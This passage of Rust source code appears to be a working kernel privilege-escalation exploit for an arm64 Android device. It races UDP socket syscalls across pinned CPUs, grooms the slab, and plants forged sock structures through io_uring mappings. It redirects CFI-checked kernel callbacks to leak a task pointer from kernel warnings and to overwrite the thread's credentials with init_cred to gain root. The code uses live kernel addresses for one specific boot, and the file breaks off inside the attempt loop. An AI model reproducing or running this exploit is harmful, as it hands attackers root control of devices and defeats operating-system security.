use std::ffi::c_void;
use std::io;
use std::mem;
use std::sync::atomic::{AtomicBool, AtomicI32, AtomicI64, AtomicU16, AtomicU32, AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;

type CInt = i32;
type CUInt = u32;
type CULong = u64;
type CSsize = isize;

const AF_INET: CInt = 2;
const AF_INET_U16: u16 = 2;
const SOCK_DGRAM: CInt = 2;
const SOL_SOCKET: CInt = 1;
const SO_ATTACH_FILTER: CInt = 26;
const SIOCGSTAMPNS_NEW: CULong = 0x8010_8907;
const MSG_DONTWAIT: CInt = 0x40;

const SYS_IO_URING_SETUP: i64 = 425;

const PROT_READ: CInt = 0x1;
const PROT_WRITE: CInt = 0x2;
const MAP_SHARED: CInt = 0x01;
const MAP_POPULATE: CInt = 0x8000;

const IORING_OFF_SQ_RING: i64 = 0;
const IORING_OFF_SQES: i64 = 0x1000_0000;

const PAYLOAD_LEN: usize = 4096;
const PORT: u16 = 45678;
const MARKER_BASE: u64 = 0x4356_4539_0000_0000; // "CVE9" + 32-bit attempt id

const SLAB_OBJS: usize = 26;
const OBJ_SIZE: usize = 0x4c0;
const MAP_LEN: usize = 32768;

// Boot 3 fe9a628e-0a02-4e35-b644-6a4633a878b1: KASLR slide 0x22e0200000.
// Target is modprobe_path+0x80 (inside the 256-byte array, past its NUL), a harmless
// writable block for the mandatory __skb_queue_tail q->prev store.
const DEFAULT_TARGET: u64 = 0xffff_ffe2_ea91_8810;
// CFI jump-table entry 22 (live table base + 22*8) -> sk_stream_kill_queues.
const DEFAULT_CALLBACK: u64 = 0xffff_ffe2_e963_fa48;
// empty_zero_page (live); [ptr+0xe8] reads as zero for sk_prot->memory_allocated.
const ZERO_PAGE_PTR: u64 = 0xffff_ffe2_eaaf_d000;

const EXPECTED_BOOT_ID: &str = "fe9a628e-0a02-4e35-b644-6a4633a878b1";

// Stage 2: CFI jump-table entry 62 -> udp_lib_unhash. Live addresses for boot 3.
const CFI_UDP_LIB_UNHASH: u64 = 0xffff_ffe2_e963_fb88;
const UDP_PROT: u64 = 0xffff_ffe2_eaa4_75b8;
const INIT_NET: u64 = 0xffff_ffe2_eaa4_e840;
const INIT_CRED: u64 = 0xffff_ffe2_ea9d_9d28;
const TASK_REAL_CRED_OFF: u64 = 0x770;
const TASK_CRED_OFF: u64 = 0x778;

const SYS_SETRESUID: i64 = 147;
const SYS_SETRESGID: i64 = 149;
const SYS_GETUID: i64 = 174;
const SYS_GETEUID: i64 = 175;
const SYS_GETGID: i64 = 176;
const SYS_GETEGID: i64 = 177;
const SYS_GETTID: i64 = 178;

#[repr(C)]
#[derive(Clone, Copy)]
struct SockAddrIn {
    sin_family: u16,
    sin_port: u16,
    sin_addr: u32,
    sin_zero: [u8; 8],
}

#[repr(C)]
#[derive(Clone, Copy, Debug)]
struct Timespec {
    tv_sec: i64,
    tv_nsec: i64,
}

#[repr(C)]
#[derive(Clone, Copy)]
struct SockFilter {
    code: u16,
    jt: u8,
    jf: u8,
    k: u32,
}

#[repr(C)]
struct SockFprog {
    len: u16,
    filter: *const SockFilter,
}

#[repr(C)]
#[derive(Default, Clone, Copy)]
struct SqOffsets {
    head: u32,
    tail: u32,
    ring_mask: u32,
    ring_entries: u32,
    flags: u32,
    dropped: u32,
    array: u32,
    resv1: u32,
    resv2: u64,
}

#[repr(C)]
#[derive(Default, Clone, Copy)]
struct CqOffsets {
    head: u32,
    tail: u32,
    ring_mask: u32,
    ring_entries: u32,
    overflow: u32,
    cqes: u32,
    flags: u32,
    resv1: u32,
    resv2: u64,
}

#[repr(C)]
#[derive(Default, Clone, Copy)]
struct IoUringParams {
    sq_entries: u32,
    cq_entries: u32,
    flags: u32,
    sq_thread_cpu: u32,
    sq_thread_idle: u32,
    features: u32,
    wq_fd: u32,
    resv: [u32; 3],
    sq_off: SqOffsets,
    cq_off: CqOffsets,
}

const _: () = assert!(mem::size_of::<IoUringParams>() == 120);

extern "C" {
    fn socket(domain: CInt, ty: CInt, protocol: CInt) -> CInt;
    fn bind(fd: CInt, addr: *const SockAddrIn, len: CUInt) -> CInt;
    fn getsockname(fd: CInt, addr: *mut SockAddrIn, len: *mut CUInt) -> CInt;
    fn close(fd: CInt) -> CInt;
    fn ioctl(fd: CInt, req: CULong, ...) -> CInt;
    fn setsockopt(fd: CInt, level: CInt, optname: CInt, val: *const c_void, len: CUInt) -> CInt;
    fn sendto(fd: CInt, buf: *const c_void, len: usize, flags: CInt, addr: *const SockAddrIn, alen: CUInt) -> CSsize;
    fn recv(fd: CInt, buf: *mut c_void, len: usize, flags: CInt) -> CSsize;
    fn sched_setaffinity(pid: CInt, cpusetsize: usize, mask: *const u64) -> CInt;
    fn syscall(num: i64, ...) -> i64;
    fn mmap(addr: *mut c_void, len: usize, prot: CInt, flags: CInt, fd: CInt, offset: i64) -> *mut c_void;
    fn munmap(addr: *mut c_void, len: usize) -> CInt;
}

fn errno() -> i32 {
    io::Error::last_os_error().raw_os_error().unwrap_or(0)
}

#[inline(always)]
fn rd_cycles() -> u64 {
    let v: u64;
    unsafe { core::arch::asm!("mrs {}, cntvct_el0", out(reg) v, options(nomem, nostack, preserves_flags)); }
    v
}

fn cntfrq() -> u64 {
    let v: u64;
    unsafe { core::arch::asm!("mrs {}, cntfrq_el0", out(reg) v, options(nomem, nostack, preserves_flags)); }
    v
}

#[inline(always)]
fn ns_to_cyc(ns: i64) -> i64 {
    (ns as i128 * cntfrq() as i128 / 1_000_000_000i128) as i64
}

#[inline(always)]
fn cyc_to_ns(c: u64) -> u64 {
    (c as u128 * 1_000_000_000u128 / cntfrq() as u128) as u64
}

#[inline(always)]
fn spin_until(t: i64) {
    while (rd_cycles() as i64) < t {
        core::hint::spin_loop();
    }
}

fn pin(cpu: usize) {
    let m: u64 = 1u64 << cpu;
    let r = unsafe { sched_setaffinity(0, 8, &m) };
    if r < 0 {
        eprintln!("pin cpu{} failed errno={}", cpu, errno());
    }
}

fn addr_loopback(port: u16) -> SockAddrIn {
    SockAddrIn { sin_family: AF_INET_U16, sin_port: port.to_be(), sin_addr: u32::from_ne_bytes([127,0,0,1]), sin_zero: [0;8] }
}

fn new_udp() -> CInt {
    unsafe { socket(AF_INET, SOCK_DGRAM, 0) }
}

fn marker_for(att: u64) -> u64 {
    MARKER_BASE | (att & 0xffff_ffff)
}

fn attach_nlattr(fd: CInt, calls: usize) -> io::Result<()> {
    let mut insns: Vec<SockFilter> = Vec::with_capacity(calls * 3 + 1);
    for _ in 0..calls {
        insns.push(SockFilter { code: 0x00, jt: 0, jf: 0, k: 8 });
        insns.push(SockFilter { code: 0x01, jt: 0, jf: 0, k: 2 });
        insns.push(SockFilter { code: 0x20, jt: 0, jf: 0, k: 0xffff_f00c });
    }
    insns.push(SockFilter { code: 0x06, jt: 0, jf: 0, k: 0xffff_ffff });
    let prog = SockFprog { len: insns.len() as u16, filter: insns.as_ptr() };
    let r = unsafe { setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &prog as *const _ as *const c_void, mem::size_of::<SockFprog>() as u32) };
    if r < 0 { Err(io::Error::last_os_error()) } else { Ok(()) }
}

struct Shared {
    epoch: AtomicU64,
    send_epoch: AtomicU64,
    fd: AtomicI32,
    targets: [AtomicI64; 6],
    enter: [AtomicI64; 6],
    exit: [AtomicI64; 6],
    res: [AtomicI32; 6],
    err: [AtomicI32; 6],
    done1: AtomicU32,
    send_sock: AtomicI32,
    send_target: AtomicI64,
    send_port: AtomicU16,
    send_marker: AtomicU64,
    send_enter: AtomicI64,
    send_exit: AtomicI64,
    res_send: AtomicI32,
    done2: AtomicU32,
    stop: AtomicBool,
    state: [AtomicU32; 6],
    worker_tid: AtomicU32,
    stage2_armed: AtomicBool,
    root_flag: AtomicBool,
    root_done: AtomicBool,
    root_setres_rg: AtomicI32,
    root_setres_errg: AtomicI32,
    root_setres_ru: AtomicI32,
    root_setres_erru: AtomicI32,
    root_uid_after: AtomicI64,
    root_euid_after: AtomicI64,
    root_uid_before: AtomicI64,
    root_euid_before: AtomicI64,
    root_gid_before: AtomicI64,
    root_egid_before: AtomicI64,
    root_gid_after: AtomicI64,
    root_egid_after: AtomicI64,
    root_tid: AtomicU32,
}

fn worker_simple(sh: Arc<Shared>, cpu: usize) {
    pin(cpu);
    sh.state[cpu].store(1, Ordering::Relaxed);
    let mut seen = 0u64;
    loop {
        if sh.stop.load(Ordering::Relaxed) { break; }
        let ep = sh.epoch.load(Ordering::Acquire);
        if ep == seen {
            core::hint::spin_loop();
            continue;
        }
        seen = ep;
        sh.state[cpu].store(2, Ordering::Relaxed);
        let target = sh.targets[cpu].load(Ordering::Relaxed);
        let fd = sh.fd.load(Ordering::Relaxed);
        spin_until(target);
        sh.state[cpu].store(3, Ordering::Relaxed);
        let t0 = rd_cycles() as i64;
        let (r, e) = if cpu == 1 {
            let a = addr_loopback(PORT);
            let r = unsafe { bind(fd, &a, mem::size_of::<SockAddrIn>() as u32) };
            let e = if r < 0 { errno() } else { 0 };
            (r, e)
        } else {
            let mut ts = Timespec { tv_sec: -99, tv_nsec: -99 };
            let r = unsafe { ioctl(fd, SIOCGSTAMPNS_NEW, &mut ts) };
            let e = if r < 0 { errno() } else { 0 };
            (r, e)
        };
        let t1 = rd_cycles() as i64;
        sh.enter[cpu].store(t0, Ordering::Relaxed);
        sh.exit[cpu].store(t1, Ordering::Relaxed);
        sh.res[cpu].store(r, Ordering::Relaxed);
        sh.err[cpu].store(e, Ordering::Relaxed);
        sh.done1.fetch_or(1u32 << cpu, Ordering::Release);
        sh.state[cpu].store(4, Ordering::Relaxed);
    }
}

fn worker_cpu5(sh: Arc<Shared>) {
    pin(5);
    let my_tid = unsafe { syscall(SYS_GETTID) } as u32;
    sh.worker_tid.store(my_tid, Ordering::Release);
    sh.state[5].store(1, Ordering::Relaxed);
    // Payload: first nlattr is 12 bytes (type 1) carrying an 8-byte attempt marker;
    // bytes 12..end are 4-byte type-1 nla attrs. bpf_skb_get_nlattr(a=8,x=2) scans the
    // entire payload because there is no type-2 attribute, stalling the receive path.
    let mut payload = vec![0u8; PAYLOAD_LEN];
    payload[0] = 12; payload[1] = 0; payload[2] = 1; payload[3] = 0;
    let mut i = 12usize;
    while i + 4 <= PAYLOAD_LEN {
        payload[i] = 4; payload[i+1] = 0; payload[i+2] = 1; payload[i+3] = 0;
        i += 4;
    }
    let mut seen1 = 0u64;
    let mut seen2 = 0u64;
    let mut polls = 0u32;
    loop {
        if sh.stop.load(Ordering::Relaxed) { break; }
        if sh.stage2_armed.load(Ordering::Relaxed) && !sh.root_done.load(Ordering::Acquire) {
            polls = polls.wrapping_add(1);
            if polls & 0x3ff == 0 {
                try_detect_root(&sh);
            }
        }
        let ep = sh.epoch.load(Ordering::Acquire);
        if ep != seen1 {
            seen1 = ep;
            sh.state[5].store(2, Ordering::Relaxed);
            let target = sh.targets[5].load(Ordering::Relaxed);
            let fd = sh.fd.load(Ordering::Relaxed);
            spin_until(target);
            sh.state[5].store(3, Ordering::Relaxed);
            let mut ts = Timespec { tv_sec: -99, tv_nsec: -99 };
            let t0 = rd_cycles() as i64;
            let r = unsafe { ioctl(fd, SIOCGSTAMPNS_NEW, &mut ts) };
            let e = if r < 0 { errno() } else { 0 };
            let t1 = rd_cycles() as i64;
            sh.enter[5].store(t0, Ordering::Relaxed);
            sh.exit[5].store(t1, Ordering::Relaxed);
            sh.res[5].store(r, Ordering::Relaxed);
            sh.err[5].store(e, Ordering::Relaxed);
            sh.done1.fetch_or(1u32 << 5, Ordering::Release);
            sh.state[5].store(4, Ordering::Relaxed);
            continue;
        }
        let se = sh.send_epoch.load(Ordering::Acquire);
        if se != seen2 {
            seen2 = se;
            sh.state[5].store(5, Ordering::Relaxed);
            let target = sh.send_target.load(Ordering::Relaxed);
            let port = sh.send_port.load(Ordering::Relaxed);
            let sfd = sh.send_sock.load(Ordering::Relaxed);
            let marker = sh.send_marker.load(Ordering::Relaxed);
            payload[4..12].copy_from_slice(&marker.to_be_bytes());
            let a = addr_loopback(port);
            spin_until(target);
            sh.state[5].store(6, Ordering::Relaxed);
            let t0 = rd_cycles() as i64;
            let r = unsafe { sendto(sfd, payload.as_ptr() as *const c_void, PAYLOAD_LEN, 0, &a, mem::size_of::<SockAddrIn>() as u32) };
            let t1 = rd_cycles() as i64;
            sh.send_enter.store(t0, Ordering::Relaxed);
            sh.send_exit.store(t1, Ordering::Relaxed);
            sh.res_send.store(r as i32, Ordering::Relaxed);
            try_detect_root(&sh);
            sh.done2.fetch_or(1, Ordering::Release);
            sh.state[5].store(7, Ordering::Relaxed);
            continue;
        }
        core::hint::spin_loop();
    }
}

fn wait_phase1(sh: &Shared, deadline: i64) -> bool {
    loop {
        let v = sh.done1.load(Ordering::Acquire);
        if v & 0x3e == 0x3e {
            return true;
        }
        if (rd_cycles() as i64) > deadline {
            return false;
        }
        core::hint::spin_loop();
    }
}

fn wait_phase2(sh: &Shared, deadline: i64) -> bool {
    loop {
        let v = sh.done2.load(Ordering::Acquire);
        if v & 1 != 0 {
            return true;
        }
        if (rd_cycles() as i64) > deadline {
            return false;
        }
        core::hint::spin_loop();
    }
}

fn setup_uring(entries: u32) -> (i32, IoUringParams) {
    let mut p = IoUringParams::default();
    let r = unsafe { syscall(SYS_IO_URING_SETUP, entries as i64, &mut p as *mut IoUringParams) };
    (r as i32, p)
}

fn make_map(fd: i32, off: i64, len: usize) -> *mut u8 {
    let ptr = unsafe { mmap(std::ptr::null_mut(), len, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_POPULATE, fd, off) };
    if ptr == (-1isize) as *mut c_void {
        return std::ptr::null_mut();
    }
    ptr as *mut u8
}

fn put_u32(t: &mut [u8], off: usize, v: u32) {
    t[off..off + 4].copy_from_slice(&v.to_le_bytes());
}

fn put_u64(t: &mut [u8], off: usize, v: u64) {
    t[off..off + 8].copy_from_slice(&v.to_le_bytes());
}

fn build_fake_sock(target: u64, callback: u64, mode: u64) -> [u8; OBJ_SIZE] {
    let mut t = [0u8; OBJ_SIZE];
    put_u32(&mut t, 0x80, 0x7fff_ffff); // skc_refcnt
    put_u64(&mut t, 0x2b8, callback);   // sk_data_ready
    match mode {
        0 => {
            // bpf_sk_reuseport_detach writes NULL to *(sk_user_data & ~7).
            // q->prev=target makes __skb_queue_tail write P to target first.
            put_u64(&mut t, 0xd8, target);       // sk_receive_queue.prev
            put_u32(&mut t, 0xe8, 0);            // sk_rmem_alloc
            put_u32(&mut t, 0x100, 0x7fff_ffff); // sk_forward_alloc
            put_u32(&mut t, 0x10c, 0x7fff_ffff); // sk_rcvbuf
            put_u64(&mut t, 0x290, target | 2);  // sk_user_data with SK_USER_DATA_BPF
        }
        1 => {
            // CFI entry 22 sk_stream_kill_queues: queue heads zero => write-queue
            // WARN at sk_stream_kill_queues+0x1f8 dumps x19=sk and x21/x22=current.
            put_u64(&mut t, 0x28, ZERO_PAGE_PTR); // sk_prot: [prot+0xe8]==0 skips reclaim
            put_u64(&mut t, 0xd8, target);        // sk_receive_queue.prev -> harmless store
            put_u32(&mut t, 0xe8, 0);             // sk_rmem_alloc
            put_u32(&mut t, 0x100, 0x7fff_ffff);  // sk_forward_alloc > skb truesize
            put_u32(&mut t, 0x10c, 0x7fff_ffff);  // sk_rcvbuf
            put_u32(&mut t, 0x148, 0);            // sk_wmem_queued
            // sk_flags@0x60 zero (not SOCK_DEAD); sk_write_queue.next@0x168 zero.
        }
        _ => {}
    }
    t
}

fn build_fake_sock_stage2(target: u64, task: u64) -> [u8; OBJ_SIZE] {
    let mut t = [0u8; OBJ_SIZE];
    put_u32(&mut t, 0x80, 0x7fff_ffff);          // skc_refcnt (avoids refcount WARN/saturation)
    put_u64(&mut t, 0x2b8, CFI_UDP_LIB_UNHASH);  // sk_data_ready -> udp_lib_unhash
    put_u64(&mut t, 0x28, UDP_PROT);             // sk_prot -> udp_prot (h.udp_table @0x158)
    put_u64(&mut t, 0x30, INIT_NET);             // skc_net -> init_net (hash_mix @0x140, prot inuse @0x178)
    put_u64(&mut t, 0x68, INIT_CRED);            // skc_node.next
    put_u64(&mut t, 0x70, task + TASK_REAL_CRED_OFF); // skc_node.pprev -> task->real_cred
    put_u64(&mut t, 0x18, INIT_CRED);            // skc_portaddr_node.next
    put_u64(&mut t, 0x20, task + TASK_CRED_OFF); // skc_portaddr_node.pprev -> task->cred
    // 0x8/0xa (udp_port_hash/udp_portaddr_hash) stay 0 -> valid hash slots.
    put_u64(&mut t, 0xd8, target);               // sk_receive_queue.prev -> harmless store
    put_u32(&mut t, 0xe8, 0);                    // sk_rmem_alloc
    put_u32(&mut t, 0x100, 0x7fff_ffff);         // sk_forward_alloc
    put_u32(&mut t, 0x10c, 0x7fff_ffff);         // sk_rcvbuf
    put_u32(&mut t, 0x148, 0);                   // sk_wmem_queued
    // sk_reuseport_cb@0x2e0 == 0 skips reuseport_detach_sock; sk_flags@0x60 == 0 (not SOCK_DEAD).
    t
}

fn fill_slots(base: *mut u8, len: usize, tmpl: &[u8; OBJ_SIZE]) {
    for i in 0..SLAB_OBJS {
        let off = i * OBJ_SIZE;
        if off + OBJ_SIZE > len {
            break;
        }
        unsafe {
            std::ptr::copy_nonoverlapping(tmpl.as_ptr(), base.add(off), OBJ_SIZE);
        }
    }
    std::sync::atomic::fence(Ordering::SeqCst);
}

#[derive(Clone, Copy)]
struct Mismatch {
    map_id: u8,
    off: usize,
    got: u64,
    exp: u64,
}

fn tmpl_word(tmpl: &[u8; OBJ_SIZE], off: usize) -> u64 {
    let mut b = [0u8; 8];
    let o = off % OBJ_SIZE;
    b.copy_from_slice(&tmpl[o..o + 8]);
    u64::from_le_bytes(b)
}

fn scan_map(base: *mut u8, tmpl: &[u8; OBJ_SIZE], map_id: u8, out: &mut Vec<Mismatch>) {
    let mut off = 0usize;
    while off + 8 <= SLAB_OBJS * OBJ_SIZE {
        let got = unsafe { std::ptr::read_volatile(base.add(off) as *const u64) };
        let exp = tmpl_word(tmpl, off);
        if got != exp {
            out.push(Mismatch { map_id, off, got, exp });
        }
        off += 8;
    }
}

fn read_enforce() -> String {
    match std::fs::read_to_string("/sys/fs/selinux/enforce") {
        Ok(s) => s.trim().to_string(),
        Err(e) => format!("ERR({})", e.raw_os_error().unwrap_or(0)),
    }
}

fn rd_boot_id() -> String {
    std::fs::read_to_string("/proc/sys/kernel/random/boot_id")
        .map(|s| s.trim().to_string())
        .unwrap_or_default()
}

fn valid_task_ptr(t: u64) -> bool {
    t >= 0xffff_ff80_0000_0000 && t < 0xffff_ffc0_0000_0000 && (t & 0x3f) == 0
}

fn parse_reg(line: &str, name: &str) -> Option<u64> {
    let idx = line.find(name)?;
    let rest = &line[idx + name.len()..];
    let tok = rest.split_whitespace().next()?;
    u64::from_str_radix(tok, 16).ok()
}

fn parse_warn_for_pid(pid: u32) -> Result<Option<(u64, u64, u64)>, i32> {
    let out = std::process::Command::new("/system/bin/logcat")
        .args(["-b", "kernel", "-d"])
        .output()
        .map_err(|e| e.raw_os_error().unwrap_or(-1))?;
    if !out.status.success() {
        return Err(out.status.code().unwrap_or(-2));
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let needle = format!("WARNING: CPU: 5 PID: {}", pid);
    let mut in_block = false;
    let mut match_block = false;
    let mut x19 = 0u64;
    let mut x21 = 0u64;
    let mut x22 = 0u64;
    let mut last: Option<(u64, u64, u64)> = None;
    for line in text.lines() {
        if line.contains("WARNING: CPU:") {
            in_block = true;
            match_block = line.contains(&needle);
            x19 = 0;
            x21 = 0;
            x22 = 0;
            continue;
        }
        if !in_block {
            continue;
        }
        if line.contains("---[ end trace") {
            if match_block && x21 != 0 && x21 == x22 && x19 != 0 {
                last = Some((x21, x22, x19));
            }
            in_block = false;
            continue;
        }
        if let Some(v) = parse_reg(line, "x21:") {
            x21 = v;
        }
        if let Some(v) = parse_reg(line, "x22:") {
            x22 = v;
        }
        if let Some(v) = parse_reg(line, "x19:") {
            x19 = v;
        }
    }
    if in_block && match_block && x21 != 0 && x21 == x22 && x19 != 0 {
        last = Some((x21, x22, x19));
    }
    Ok(last)
}

fn try_detect_root(sh: &Shared) {
    if !sh.stage2_armed.load(Ordering::Acquire) || sh.root_done.load(Ordering::Acquire) {
        return;
    }
    let uid = unsafe { syscall(SYS_GETUID) } as i32;
    let euid = unsafe { syscall(SYS_GETEUID) } as i32;
    if uid != 0 && euid != 0 {
        return;
    }
    if sh.root_flag.swap(true, Ordering::AcqRel) {
        return;
    }
    // The callback ran in this CPU5 worker thread and replaced its cred pointers
    // with init_cred. Do not print from this thread: after the swap its SELinux SID
    // is u:r:kernel:s0 and writes to the adbd-owned stdout socket are denied, which
    // would make Rust's println! panic (and panic=abort kills the process).
    let tid = unsafe { syscall(SYS_GETTID) } as i32;
    let gid = unsafe { syscall(SYS_GETGID) } as i32;
    let egid = unsafe { syscall(SYS_GETEGID) } as i32;
    sh.root_tid.store(tid as u32, Ordering::Relaxed);
    sh.root_uid_before.store(uid as i64, Ordering::Relaxed);
    sh.root_euid_before.store(euid as i64, Ordering::Relaxed);
    sh.root_gid_before.store(gid as i64, Ordering::Relaxed);
    sh.root_egid_before.store(egid as i64, Ordering::Relaxed);

    // Raw per-thread credential normalization: setresgid(0,0,0), setresuid(0,0,0).
    let rg = unsafe { syscall(SYS_SETRESGID, 0i64, 0i64, 0i64) } as i32;
    let rg_err = if rg < 0 { errno() } else { 0 };
    let ru = unsafe { syscall(SYS_SETRESUID, 0i64, 0i64, 0i64) } as i32;
    let ru_err = if ru < 0 { errno() } else { 0 };
    let uid2 = unsafe { syscall(SYS_GETUID) } as i32;
    let euid2 = unsafe { syscall(SYS_GETEUID) } as i32;
    let gid2 = unsafe { syscall(SYS_GETGID) } as i32;
    let egid2 = unsafe { syscall(SYS_GETEGID) } as i32;

    sh.root_setres_rg.store(rg, Ordering::Relaxed);
    sh.root_setres_errg.store(rg_err, Ordering::Relaxed);
    sh.root_setres_ru.store(ru, Ordering::Relaxed);
    sh.root_setres_erru.store(ru_err, Ordering::Relaxed);
    sh.root_uid_after.store(uid2 as i64, Ordering::Relaxed);
    sh.root_euid_after.store(euid2 as i64, Ordering::Relaxed);
    sh.root_gid_after.store(gid2 as i64, Ordering::Relaxed);
    sh.root_egid_after.store(egid2 as i64, Ordering::Relaxed);

    // The main thread reads /proc/self/task/<root_tid>/{status,attr/current} after
    // root_done; this worker must not touch /proc after its SID becomes kernel.
    sh.root_done.store(true, Ordering::Release);
}

fn now_ns() -> u64 {
    cyc_to_ns(rd_cycles())
}

fn rel_ns(v: i64, t: i64) -> i64 {
    if v == 0 { return -999999; }
    let d = v - t;
    if d >= 0 { cyc_to_ns(d as u64) as i64 } else { -(cyc_to_ns((-d) as u64) as i64) }
}

fn elapsed_ms(start: u64) -> u64 {
    cyc_to_ns(rd_cycles().saturating_sub(start)) / 1_000_000
}

fn median_i64(v: &[i64]) -> i64 {
    let mut s = v.to_vec();
    s.sort_unstable();
    s[s.len() / 2]
}

fn main() {
    let start_cyc = rd_cycles();
    let args: Vec<String> = std::env::args().collect();
    let max_attempts: usize = args.get(1).and_then(|s| s.parse().ok()).unwrap_or(20);
    let d_ns: i64 = args.get(2).and_then(|s| s.parse().ok()).unwrap_or(400);
    let stagger_ns: i64 = args.get(3).and_then(|s| s.parse().ok()).unwrap_or(100);
    let tclose_ns: i64 = args.get(4).and_then(|s| s.parse().ok()).unwrap_or(30000);
    let calls: usize = args.get(5).and_then(|s| s.parse().ok()).unwrap_or(100);
    let lead1_ns: i64 = args.get(6).and_then(|s| s.parse().ok()).unwrap_or(20000);
    let lead2_ns: i64 = args.get(7).and_then(|s| s.parse().ok()).unwrap_or(5000);
    let extra_ns: i64 = args.get(8).and_then(|s| s.parse().ok()).unwrap_or(50000);
    let slabs: usize = args.get(9).and_then(|s| s.parse().ok()).unwrap_or(128);
    let first_t: usize = args.get(10).and_then(|s| s.parse().ok()).unwrap_or(2);
    let target: u64 = match args.get(11) {
        Some(s) => u64::from_str_radix(s.trim_start_matches("0x"), 16).unwrap_or(DEFAULT_TARGET),
        None => DEFAULT_TARGET,
    };
    let callback: u64 = match args.get(12) {
        Some(s) => u64::from_str_radix(s.trim_start_matches("0x"), 16).unwrap_or(DEFAULT_CALLBACK),
        None => DEFAULT_CALLBACK,
    };
    let mode: u64 = args.get(13).and_then(|s| s.parse().ok()).unwrap_or(1);
    let warm: u64 = args.get(14).and_then(|s| s.parse().ok()).unwrap_or(0);
    let rounds: usize = args.get(15).and_then(|s| s.parse().ok()).unwrap_or(8);
    let adapt: u64 = args.get(16).and_then(|s| s.parse().ok()).unwrap_or(1);
    let adapt_win: usize = args.get(17).and_then(|s| s.parse().ok()).unwrap_or(5);

    let boot_id = rd_boot_id();
    let boot_ok = boot_id == EXPECTED_BOOT_ID;
    println!("BOOT_ID actual={} expected={} match={} elapsed_ms={}", boot_id, EXPECTED_BOOT_ID, boot_ok, elapsed_ms(start_cyc));
    if !boot_ok {
        println!("ABORT boot_id mismatch; live addresses are boot-specific");
        return;
    }

    println!("RECLAIM start max_attempts={} D_ns={} stagger_ns={} Tclose_ns={} calls={} lead1_ns={} lead2_ns={} extra_ns={} slabs={} first_t={} target={:#x} callback={:#x} mode={} warm={} rounds={} adapt={} adapt_win={} cntfrq={} enforce_before={} elapsed_ms={}",
        max_attempts, d_ns, stagger_ns, tclose_ns, calls, lead1_ns, lead2_ns, extra_ns,
        slabs, first_t, target, callback, mode, warm, rounds, adapt, adapt_win, cntfrq(), read_enforce(), elapsed_ms(start_cyc));

    if slabs < 16 {
        println!("ABORT slabs too small");
        return;
    }

    pin(0);

    // Keep the net timestamp static key enabled across attempts.
    let keep = new_udp();
    if keep >= 0 {
        let a = addr_loopback(0);
        let _ = unsafe { bind(keep, &a, mem::size_of::<SockAddrIn>() as u32) };
        let mut ts = Timespec { tv_sec: 0, tv_nsec: 0 };
        let _ = unsafe { ioctl(keep, SIOCGSTAMPNS_NEW, &mut ts) };
    }

    let send_sock = new_udp();
    if send_sock < 0 {
        println!("send_sock create failed errno={}", errno());
        return;
    }

    let sh = Arc::new(Shared {
        epoch: AtomicU64::new(0),
        send_epoch: AtomicU64::new(0),
        fd: AtomicI32::new(-1),
        targets: [const { AtomicI64::new(0) }; 6],
        enter: [const { AtomicI64::new(0) }; 6],
        exit: [const { AtomicI64::new(0) }; 6],
        res: [const { AtomicI32::new(-999) }; 6],
        err: [const { AtomicI32::new(0) }; 6],
        done1: AtomicU32::new(0),
        send_sock: AtomicI32::new(send_sock),
        send_target: AtomicI64::new(0),
        send_port: AtomicU16::new(PORT),
        send_marker: AtomicU64::new(0),
        send_enter: AtomicI64::new(0),
        send_exit: AtomicI64::new(0),
        res_send: AtomicI32::new(-999),
        done2: AtomicU32::new(0),
        stop: AtomicBool::new(false),
        state: [const { AtomicU32::new(0) }; 6],
        worker_tid: AtomicU32::new(0),
        stage2_armed: AtomicBool::new(false),
        root_flag: AtomicBool::new(false),
        root_done: AtomicBool::new(false),
        root_setres_rg: AtomicI32::new(-999),
        root_setres_errg: AtomicI32::new(0),
        root_setres_ru: AtomicI32::new(-999),
        root_setres_erru: AtomicI32::new(0),
        root_uid_after: AtomicI64::new(-1),
        root_euid_after: AtomicI64::new(-1),
        root_uid_before: AtomicI64::new(-1),
        root_euid_before: AtomicI64::new(-1),
        root_gid_before: AtomicI64::new(-1),
        root_egid_before: AtomicI64::new(-1),
        root_gid_after: AtomicI64::new(-1),
        root_egid_after: AtomicI64::new(-1),
        root_tid: AtomicU32::new(0),
    });

    // ---- Groom UDP slabs on CPU0 (multi-round) ----
    let n = slabs * SLAB_OBJS;
    let mut handles = Vec::new();

    // Held mappings/fds are intentionally kept alive to preserve the fake-sock pages.
    let mut held: Vec<(i32, *mut u8, *mut u8)> = Vec::new();
    let mut attempts_done = 0usize;
    let mut bind_errs = 0usize;
    let mut attach_errs = 0usize;
    let mut uring_errs = 0usize;
    let mut total_mismatch_attempts = 0usize;
    let mut stage = 1u32;
    let mut task_ptr = 0u64;
    let mut att_global = 0usize;
    let mut d_hist: Vec<i64> = Vec::new();
    let mut first_round = true;
    let mut rounds_done = 0usize;

    'rounds: for round in 0..rounds.max(1) {
        if att_global >= max_attempts { break; }
        rounds_done = round + 1;

        let g0 = rd_cycles();
        let mut batch: Vec<i32> = Vec::with_capacity(n);
        let mut alloc_fail = 0usize;
        for _ in 0..n {
            let fd = new_udp();
            if fd < 0 { alloc_fail += 1; }
            batch.push(fd);
        }
        let g1 = rd_cycles();
        // Free all non-kept sockets in allocation order; keep i % 26 == 0.
        for i in 0..n {
            if i % SLAB_OBJS != 0 {
                if batch[i] >= 0 {
                    unsafe { close(batch[i]); }
                }
            }
        }
        let g2 = rd_cycles();
        println!("GROOM round={} slabs={} objs={} alloc_fail={} std_alloc_us={} std_free_us={} keep_fds={} d_hist={:?} elapsed_ms={}",
            round, slabs, n, alloc_fail, cyc_to_ns(g1 - g0) / 1000, cyc_to_ns(g2 - g1) / 1000, slabs, d_hist, elapsed_ms(start_cyc));

        if first_round {
            for cpu in 1..=4 {
                let s = sh.clone();
                handles.push(thread::spawn(move || worker_simple(s, cpu)));
            }
            {
                let s = sh.clone();
                handles.push(thread::spawn(move || worker_cpu5(s)));
            }
            thread::sleep(std::time::Duration::from_millis(5));
            println!("THREADS_READY elapsed_ms={}", elapsed_ms(start_cyc));
            first_round = false;
        }

        let mut t = first_t;
        let max_t = slabs.saturating_sub(3);
        let mut round_att = 0usize;

        while att_global < max_attempts && t <= max_t {
            let att = att_global;
            att_global += 1;
            round_att += 1;
            let tmpl = if stage == 1 {
                build_fake_sock(target, callback, mode)
            } else {
                build_fake_sock_stage2(target, task_ptr)
            };
            let idx = t * SLAB_OBJS;
            let fd = batch[idx];
